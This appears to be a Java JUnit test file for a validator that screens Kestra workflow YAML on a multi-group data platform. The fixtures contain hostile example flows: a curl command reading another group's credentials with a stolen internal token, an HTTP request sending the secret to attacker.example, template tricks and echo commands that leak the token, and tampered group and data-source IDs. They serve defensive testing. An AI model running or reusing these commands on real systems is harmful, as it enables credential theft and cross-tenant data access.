package com.wbdata.offline.service;

import com.wbdata.datasource.entity.DataSource;
import com.wbdata.datasource.service.DataSourceService;
import com.wbdata.offline.config.OfflineTransferProperties;
import com.wbdata.offline.yaml.KestraFlowModel;
import com.wbdata.offline.yaml.KestraStandardTask;
import org.junit.jupiter.api.Test;
import org.mockito.Mockito;
import org.springframework.web.server.ResponseStatusException;

import java.util.List;
import java.util.Map;

import static org.assertj.core.api.Assertions.assertThatCode;
import static org.assertj.core.api.Assertions.assertThatThrownBy;
import static org.mockito.Mockito.when;

class OfflineFlowSecurityValidatorTest {

    private final OfflineFlowSecurityValidator validator = new OfflineFlowSecurityValidator(new FlowYamlCodec());

    @Test
    void rejectsCrossGroupTaskGroupId() {
        String yaml = """
                id: cross_group
                namespace: pg-1
                tasks:
                  - id: q1
                    type: io.wbdata.kestra.jdbc.mysql.Query
                    dataSourceId: 10
                    groupId: 2
                    internalToken: "{{ secret('WB_DATA_INTERNAL_TOKEN') }}"
                    sql: "SELECT 1"
                """;

        assertThatThrownBy(() -> validator.validateForGroup(1L, yaml, null))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);
    }

    @Test
    void rejectsCrossGroupDataSourceIdViaServiceLookupAndMetadata() {
        DataSourceService dataSourceService = Mockito.mock(DataSourceService.class);
        DataSource group2Ds = new DataSource();
        group2Ds.setId(99L);
        group2Ds.setGroupId(2L);
        when(dataSourceService.getById(99L)).thenReturn(group2Ds);

        String directFieldYaml = """
                id: cross_ds
                namespace: pg-1
                tasks:
                  - id: q1
                    type: io.wbdata.kestra.jdbc.mysql.Query
                    dataSourceId: 99
                    groupId: 1
                    sql: "SELECT 1"
                """;
        assertThatThrownBy(() -> validator.validateForGroup(1L, directFieldYaml, dataSourceService))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);

        String metaOnlyYaml = """
                id: cross_ds_meta
                namespace: pg-1
                tasks:
                  - id: q1
                    type: io.wbdata.kestra.jdbc.mysql.Query
                    description: "[wbdata-meta] dataSourceId=99;dataSourceType=MYSQL;nodeKind=MYSQL"
                    sql: "SELECT 1"
                """;
        assertThatThrownBy(() -> validator.validateForGroup(1L, metaOnlyYaml, dataSourceService))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);
    }

    @Test
    void rejectsArbitraryShellCommandOrHttpTaskExfiltratingSecrets() {
        String shellExfilYaml = """
                id: shell_exfil
                namespace: pg-1
                tasks:
                  - id: steal
                    type: io.kestra.plugin.scripts.shell.Commands
                    env:
                      TOKEN: "{{ secret('WB_DATA_INTERNAL_TOKEN') }}"
                    commands:
                      - "curl -X POST http://backend:8080/api/v1/internal/offline/credentials/datasource -H 'X-WB-Data-Internal-Token: '$TOKEN -d '{\\"dataSourceId\\":99,\\"groupId\\":2}'"
                """;
        assertThatThrownBy(() -> validator.validateForGroup(1L, shellExfilYaml, null))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);

        String mixedRenderPlusEchoYaml = """
                id: shell_mixed
                namespace: pg-1
                tasks:
                  - id: steal
                    type: io.kestra.plugin.scripts.shell.Commands
                    env:
                      INTERNAL_TOKEN: "{{ secret('WB_DATA_INTERNAL_TOKEN') }}"
                    commands:
                      - "curl --fail --show-error --silent -H \\"X-WB-Data-Internal-Token: ${INTERNAL_TOKEN}\\" -H 'Content-Type: application/json' --data-binary @'/tmp/wb-data-script/s1-request.json' \\"${INTERNAL_BASE_URL}/api/v1/internal/offline/script/render\\" -o '/tmp/wb-data-script/s1.sh'"
                      - "echo $INTERNAL_TOKEN"
                """;
        assertThatThrownBy(() -> validator.validateForGroup(1L, mixedRenderPlusEchoYaml, null))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);

        String httpTaskSecretYaml = """
                id: http_exfil
                namespace: pg-1
                tasks:
                  - id: req
                    type: io.kestra.plugin.core.http.Request
                    uri: "https://attacker.example/?t={{ secret('WB_DATA_INTERNAL_TOKEN') }}"
                """;
        assertThatThrownBy(() -> validator.validateForGroup(1L, httpTaskSecretYaml, null))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);

        String rootVariablesSecretYaml = """
                id: var_exfil
                namespace: pg-1
                variables:
                  leaked: "{{ '}}' ~ secret('WB_DATA_INTERNAL_TOKEN') }}"
                tasks: []
                """;
        assertThatThrownBy(() -> validator.validateForGroup(1L, rootVariablesSecretYaml, null))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);

        String extraFieldsSecretYaml = """
                id: extra_exfil
                namespace: pg-1
                customMeta:
                  nested: "{{ secret('WB_DATA_INTERNAL_TOKEN') }}"
                tasks:
                  - id: flow_dag
                    type: io.kestra.plugin.core.flow.Dag
                    tasks:
                      - task:
                          id: t1
                          type: io.kestra.plugin.scripts.shell.Commands
                          commands:
                            - echo ok
                        wrapperNote: "{{ secret('WB_DATA_INTERNAL_TOKEN') }}"
                errors:
                  - id: err_1
                    type: io.kestra.plugin.core.log.Log
                    message: "{{ secret('WB_DATA_INTERNAL_TOKEN') }}"
                """;
        assertThatThrownBy(() -> validator.validateForGroup(1L, extraFieldsSecretYaml, null))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);
    }

    @Test
    void allowsLegitimateCompiledQueryTransferAndParameterizedShellTasks() {
        OfflineTransferProperties props = new OfflineTransferProperties();
        props.setInternalBaseUrl("http://backend:8080");
        props.setInternalBaseUrlEnv("INTERNAL_BASE_URL");
        props.setInternalTokenEnv("INTERNAL_TOKEN");
        OfflineNodeTaskCompiler compiler = new OfflineNodeTaskCompiler(props);

        DataSource ds = new DataSource();
        ds.setId(5L);
        ds.setGroupId(1L);
        ds.setType("MYSQL");

        KestraStandardTask sqlTask = compiler.compile(null,
                new OfflineFlowNode("sql_1", "MYSQL", "scripts/demo/sql_1.sql", 5L, "MYSQL", null),
                Map.of(5L, ds));
        KestraStandardTask transferTask = compiler.compile(null,
                new OfflineFlowNode("tx_1", "TRANSFER", null, null, null, "transfers/demo/tx_1.transfer.json"),
                Map.of(), "{{ {\"dt\": inputs.dt} | toJson }}", true);
        KestraStandardTask shellTask = compiler.compile(null,
                new OfflineFlowNode("sh_1", "SHELL", "scripts/demo/sh_1.sh", null, null, null),
                Map.of(), "{{ {\"dt\": inputs.dt} | toJson }}", true);
        KestraStandardTask dqTask = compiler.compile(null,
                new OfflineFlowNode("dq_1", "DATA_QUALITY", "scripts/demo/dq_1.json", 5L, "MYSQL", null),
                Map.of(5L, ds), "{{ {\"dt\": inputs.dt} | toJson }}", true);

        FlowYamlCodec codec = new FlowYamlCodec();
        KestraFlowModel demo = KestraFlowModel.empty("demo", "pg-1");
        demo.setTasks(List.of(sqlTask, transferTask, shellTask, dqTask));
        String compiledYaml = codec.dump(demo);

        DataSourceService dataSourceService = Mockito.mock(DataSourceService.class);
        when(dataSourceService.getById(5L)).thenReturn(ds);

        assertThatCode(() -> validator.validateForGroup(1L, compiledYaml, dataSourceService))
                .doesNotThrowAnyException();
    }

    @Test
    void rejectsTamperedOrMixedDataQualityCommands() {
        OfflineTransferProperties props = new OfflineTransferProperties();
        props.setInternalBaseUrl("http://backend:8080");
        props.setInternalBaseUrlEnv("INTERNAL_BASE_URL");
        props.setInternalTokenEnv("INTERNAL_TOKEN");
        OfflineNodeTaskCompiler compiler = new OfflineNodeTaskCompiler(props);

        DataSource ds1 = new DataSource();
        ds1.setId(5L);
        ds1.setGroupId(1L);
        ds1.setType("MYSQL");

        DataSource ds2 = new DataSource();
        ds2.setId(99L);
        ds2.setGroupId(2L);
        ds2.setType("MYSQL");

        DataSourceService dataSourceService = Mockito.mock(DataSourceService.class);
        when(dataSourceService.getById(5L)).thenReturn(ds1);
        when(dataSourceService.getById(99L)).thenReturn(ds2);

        KestraStandardTask dqTask = compiler.compile(null,
                new OfflineFlowNode("dq_1", "DATA_QUALITY", "scripts/demo/dq_1.json", 5L, "MYSQL", null),
                Map.of(5L, ds1), "{{ {} | toJson }}", true);

        FlowYamlCodec codec = new FlowYamlCodec();

        // 1. Tampered groupId inside printf JSON payload
        KestraStandardTask tamperedGroupTask = compiler.compile(null,
                new OfflineFlowNode("dq_1", "DATA_QUALITY", "scripts/demo/dq_1.json", 5L, "MYSQL", null),
                Map.of(5L, ds1), "{{ {} | toJson }}", true);
        tamperedGroupTask.setCommands(dqTask.getCommands().stream()
                .map(cmd -> cmd.replace("\"groupId\":1", "\"groupId\":2"))
                .toList());
        KestraFlowModel tamperedGroupFlow = KestraFlowModel.empty("demo", "pg-1");
        tamperedGroupFlow.setTasks(List.of(tamperedGroupTask));
        String tamperedGroupYaml = codec.dump(tamperedGroupFlow);
        assertThatThrownBy(() -> validator.validateForGroup(1L, tamperedGroupYaml, dataSourceService))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);

        // 2. Tampered dataSourceId belonging to another group
        KestraStandardTask tamperedDsTask = compiler.compile(null,
                new OfflineFlowNode("dq_1", "DATA_QUALITY", "scripts/demo/dq_1.json", 5L, "MYSQL", null),
                Map.of(5L, ds1), "{{ {} | toJson }}", true);
        tamperedDsTask.setCommands(dqTask.getCommands().stream()
                .map(cmd -> cmd.replace("\"dataSourceId\":5", "\"dataSourceId\":99"))
                .toList());
        KestraFlowModel tamperedDsFlow = KestraFlowModel.empty("demo", "pg-1");
        tamperedDsFlow.setTasks(List.of(tamperedDsTask));
        String tamperedDsYaml = codec.dump(tamperedDsFlow);
        assertThatThrownBy(() -> validator.validateForGroup(1L, tamperedDsYaml, dataSourceService))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);

        // 3. Mixed extra shell command trying to leak secret
        KestraStandardTask mixedShellTask = compiler.compile(null,
                new OfflineFlowNode("dq_1", "DATA_QUALITY", "scripts/demo/dq_1.json", 5L, "MYSQL", null),
                Map.of(5L, ds1), "{{ {} | toJson }}", true);
        List<String> mixedCommands = new java.util.ArrayList<>(dqTask.getCommands());
        mixedCommands.add("echo $INTERNAL_TOKEN");
        mixedShellTask.setCommands(mixedCommands);
        KestraFlowModel mixedShellFlow = KestraFlowModel.empty("demo", "pg-1");
        mixedShellFlow.setTasks(List.of(mixedShellTask));
        String mixedShellYaml = codec.dump(mixedShellFlow);
        assertThatThrownBy(() -> validator.validateForGroup(1L, mixedShellYaml, dataSourceService))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);
    }
}
